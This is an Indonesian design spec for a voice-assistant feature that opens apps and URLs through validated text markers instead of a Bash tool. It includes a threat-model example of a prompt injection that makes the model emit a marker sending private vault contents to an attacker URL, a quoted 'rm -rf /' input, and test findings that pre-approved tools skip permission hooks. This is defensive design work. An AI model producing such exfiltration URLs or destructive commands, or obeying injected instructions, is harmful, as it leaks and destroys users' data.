# Buka Aplikasi dan URL Lewat Suara

**Tanggal:** 2026-09-08
**Status:** Desain, menunggu tinjauan pengguna

---

## 1. Tujuan

Pengguna bisa berkata *"buka chrome"*, *"buka vscode"*, atau *"buka youtube"*
dan LYRA membukanya di komputer — tanpa mengembalikan satu pun tool tulis ke
sesi Claude Code, dan tanpa bergantung pada plumbing izin Claude Code yang
terbukti tidak bisa dipercaya (lihat bagian 3).

## 2. Batasan yang membentuk desain

- **Akses tulis Claude tetap dicabut.** `TOOL_DIPAKAI` tetap
  `["Read", "Glob", "Grep"]`. Fitur ini tidak boleh menjadi alasan
  mengembalikan `Bash`, `Write`, atau `Edit` — lihat 3.
- **Nama aplikasi datang dari pengguna, bukan dari model.** Model hanya
  memilih dari daftar yang sudah ditulis pengguna di config; ia tidak pernah
  menyebut path executable.
- **Aplikasi dibuka tanpa dialog.** Diputuskan pengguna saat brainstorming
  2026-09-08: aplikasi yang sudah didaftarkan sendiri berarti sudah
  diizinkan, dan alur suara harus tetap cepat. Salah dengar yang namanya
  tidak ada di daftar cukup dijawab "tidak kenal aplikasi itu".
- **URL SELALU dikonfirmasi.** Awalnya diputuskan bebas tanpa dialog, dengan
  alasan browser punya sandbox sendiri. **Alasan itu keliru dan direvisi
  2026-09-08 setelah tinjauan kode**: ancamannya bukan situsnya berbahaya,
  melainkan alamatnya sendiri bisa MEMBAWA DATA KELUAR. Model masih punya
  `Read`, dan `main.py` menyisipkan isi vault pribadi ke setiap prompt —
  suntikan perintah di berkas mana pun yang dibaca model bisa menghasilkan
  `[BUKA https://penyerang/?data=<isi vault>]`, dan karena penandanya dibuang
  sebelum diucapkan, tidak ada satu pun tanda yang terlihat atau terdengar.
  Dialog konfirmasi menampilkan URL lengkapnya, jadi upaya semacam itu
  terlihat. Tidak ada cara bertanya berarti tidak dibuka.
- **Tidak ada dependensi baru.** `subprocess`, `shutil`, dan `webbrowser`
  semuanya pustaka standar Python. Biaya Rp 0, sesuai batasan anggaran
  pengguna.

## 3. Kenapa BUKAN lewat tool Bash

Ini bagian terpenting dari spec ini. Fitur "menjalankan sesuatu di komputer"
secara naluriah dikerjakan dengan menghidupkan `Bash` di `TOOL_DIPAKAI`. Itu
salah, dan alasannya sudah diukur.

Diselidiki 2026-09-08 di Claude Code **2.1.263** (bukti lengkap di
`spikes/HASIL.md`):

| Uji | Konfigurasi | Hasil |
|---|---|---|
| A | `Bash` ada di `--allowedTools` (produksi lama) | Folder di luar proyek **dibuat**, hook **tidak dipanggil** |
| C | `Bash` tidak di `--allowedTools`, `mkdir` di luar cwd | Ditolak pembatasan direktori kerja |
| E2 | idem, `echo halo` | **Jalan tanpa izin apa pun** |
| E3 | idem, `Start-Process notepad` | Ditolak: "This command requires approval" |

Tiga kesimpulan yang membentuk desain ini:

1. **Akar insiden 2026-09-03 adalah `--allowedTools`, bukan hook yang rusak.**
   Tool yang disebut di sana sudah disetujui di muka, sehingga seluruh alur
   izin — termasuk hook `PreToolUse` — dilewati.
2. **Hook `PreToolUse` tidak terpanggil di satu pun konfigurasi.** Claude Code
   sekarang memakai sandbox plus `--permission-prompts` (bawaan `host`).
   Karena LYRA tidak menyediakan handler-nya, apa pun yang butuh izin
   **langsung ditolak, bukan ditanyakan** — penyakit yang sama dengan
   `--permission-mode manual` dulu.
3. **Jadi tidak ada jalur menyetujui.** Membangun fitur ini di atas Bash
   berarti memilih antara "semua ditolak" atau "semua lolos tanpa ditanya".
   Keduanya buruk.

Karena itu fitur ini memakai pola yang sudah terbukti di proyek ini:
`catat.py`. Model **mengusulkan** lewat penanda teks biasa; Python milik LYRA
yang memvalidasi dan menjalankan. Tidak ada tool baru, tidak ada hook yang
perlu dipercaya.

## 4. Rancangan

### 4.1 Penanda

Model menjawab dengan baris berpenanda, persis pola `[CATAT ...]`:

```
[BUKA chrome]
[BUKA https://youtube.com]
```

Aturannya sama dengan `catat.py`: pencocokan `IGNORECASE` (model tidak selalu
menyalin penanda persis), satu penanda satu baris, dan **penanda dipisahkan
di `agent.py` sebelum ringkasan dihitung**. Yang terakhir bukan detail gaya:
`ambil_ringkasan()` memakai baris TERAKHIR, dan `watak.md` menyuruh model
menaruh kalimat ucapannya di sana — kalau penandanya masih ada, penanda itu
yang dibacakan keras-keras lewat speaker.

### 4.2 Modul baru `lyra/buka.py`

Satu-satunya kode di LYRA yang menjalankan proses. Dua fungsi publik:

- `pisahkan(jawaban) -> (teks_bersih, list[str])` — memungut sasaran dari
  penanda, membuang penandanya dari teks.
- `jalankan(sasaran, aplikasi) -> str` — memvalidasi lalu membuka;
  mengembalikan keterangan singkat untuk ditampilkan/diucapkan.

`jalankan()` menolak, bukan menebak, kalau:

- sasaran mengandung baris baru atau kosong;
- sasaran bukan URL dan namanya tidak ada di daftar aplikasi;
- sasaran berupa URL dengan skema selain `http`/`https` (menolak `file:`,
  `javascript:`, `data:`).

### 4.3 Cara membukanya

- **URL** → `webbrowser.open(url)` setelah skema divalidasi.
- **Aplikasi** → path diambil dari daftar config berdasarkan nama, lalu
  `subprocess.Popen([path])` — **daftar argumen, tidak pernah `shell=True`**.

**Jebakan Windows yang sudah pernah menipu proyek ini.** Nilai config boleh
berupa nama pendek (`code`, `notepad`), bukan path lengkap. Di Windows,
`subprocess` **tidak bisa** memanggil nama yang sebenarnya berkas `.cmd`/`.bat`
— gagal dengan `FileNotFoundError`. Ini persis masalah yang sudah pernah kena
untuk `claude` dan dipecahkan `cari_claude()` di `agent.py` dengan
`shutil.which("claude.cmd")`. Jadi `buka.py` harus meresolusi nama lewat
`shutil.which()` lebih dulu, dan menolak dengan pesan jelas kalau tidak
ketemu — bukan melempar traceback. `code` (VS Code) adalah contoh nyata yang
akan kena: ia `code.cmd`.

Konsekuensi yang disengaja: karena argumennya daftar dan path-nya datang dari
config (bukan dari model), tidak ada jalur injeksi shell sama sekali. Ini
alasan yang sama kenapa `permissions.py` memperlakukan `$( )`, backtick, dan
`>` sebagai bahaya — di sini bentuk itu tidak pernah bisa terbentuk.

### 4.4 Konfigurasi

Bagian baru di `config/lyra.toml`:

```toml
[aplikasi]
chrome = "C:/Program Files/Google/Chrome/Application/chrome.exe"
vscode = "code"
notepad = "notepad.exe"
```

**Garis miring depan, bukan backslash.** `_simpan()` menulis nilainya sebagai
string TOML biasa, dan backslash mentah di situ membuat seluruh berkas tidak
bisa diurai — LYRA gagal menyala, bukan sekadar kehilangan satu setelan.
Kuncinya juga ikut dikutip, karena `"google chrome" = "..."` sah di TOML dan
merusak berkas dengan cara yang sama kalau ditulis ulang tanpa kutip.

**`_simpan()` di `config.py` WAJIB ikut diubah.** `config.py` menulis ulang
seluruh TOML dengan tangan; bagian yang cuma ditambahkan ke `muat()` akan
lenyap diam-diam begitu pengguna mengganti proyek aktif. Jebakan ini sudah
pernah kena untuk `vault` dan `nama`, sudah tercatat di CLAUDE.md, dan
berlaku persis sama di sini. Ada tesnya.

### 4.5 Model perlu tahu daftarnya

Nama aplikasi yang tersedia disisipkan ke system prompt lewat
`_siapkan_prompt()` di `agent.py`, mengikuti cara path tugas dan agenda
disisipkan sekarang. Tanpa ini model akan mengarang nama dan setiap perintah
berakhir "tidak dikenal".

## 5. Keamanan

Permukaan serangannya sengaja dibuat sangat kecil:

- Model **tidak bisa menyebut path executable** — hanya kunci dari daftar
  pengguna. `[BUKA rm -rf /]` hanya menghasilkan "nama tidak dikenal".
- Tidak ada shell, jadi tidak ada injeksi.
- URL dibatasi skema `http`/`https`, jadi tidak bisa dipakai membuka berkas
  lokal atau menjalankan `javascript:`.
- Daftar aplikasi ditulis pengguna sendiri, tidak pernah oleh LYRA.

Risiko yang diterima secara sadar: salah dengar bisa membuka aplikasi yang
salah dari daftar, atau URL yang salah. Keduanya mudah ditutup pengguna dan
tidak merusak apa pun. Ini yang dipertukarkan demi alur suara tanpa dialog.

## 6. Pengujian

Semua terjangkau pytest tanpa membuka aplikasi sungguhan (peluncuran di-mock):

- penanda terurai benar, termasuk huruf besar-kecil campur;
- penanda **tidak ikut terucap** — teks bersihnya tidak mengandung `[BUKA`;
- nama di luar daftar ditolak;
- URL berskema `file:`, `javascript:`, `data:` ditolak;
- peluncuran memakai daftar argumen, bukan string shell;
- nama pendek diresolusi lewat `shutil.which()`, dan yang tidak ketemu
  memberi pesan jelas, bukan traceback;
- daftar `[aplikasi]` selamat melewati `_simpan()`.

Satu uji manual di akhir: ucapkan *"buka chrome"* dan pastikan Chrome benar-
benar terbuka. Ini di luar jangkauan pytest, seperti semua perilaku browser
di proyek ini.

## 7. Yang sengaja TIDAK dikerjakan

- **Menutup aplikasi lewat suara.** Membuka dan menutup adalah dua fitur;
  menutup butuh mencocokkan proses yang berjalan dan bisa mematikan pekerjaan
  yang belum disimpan. Ditunda sampai ada permintaan nyata.
- **Membuka berkas atau folder tertentu.** Itu membutuhkan model menyebut
  path, yang justru batas keamanan yang dijaga desain ini.
- **Mengembalikan `Bash`.** Tetap dilarang sampai ada bukti baru bahwa hook
  benar-benar dipanggil. Fitur ini dirancang supaya larangan itu tidak perlu
  dilanggar.
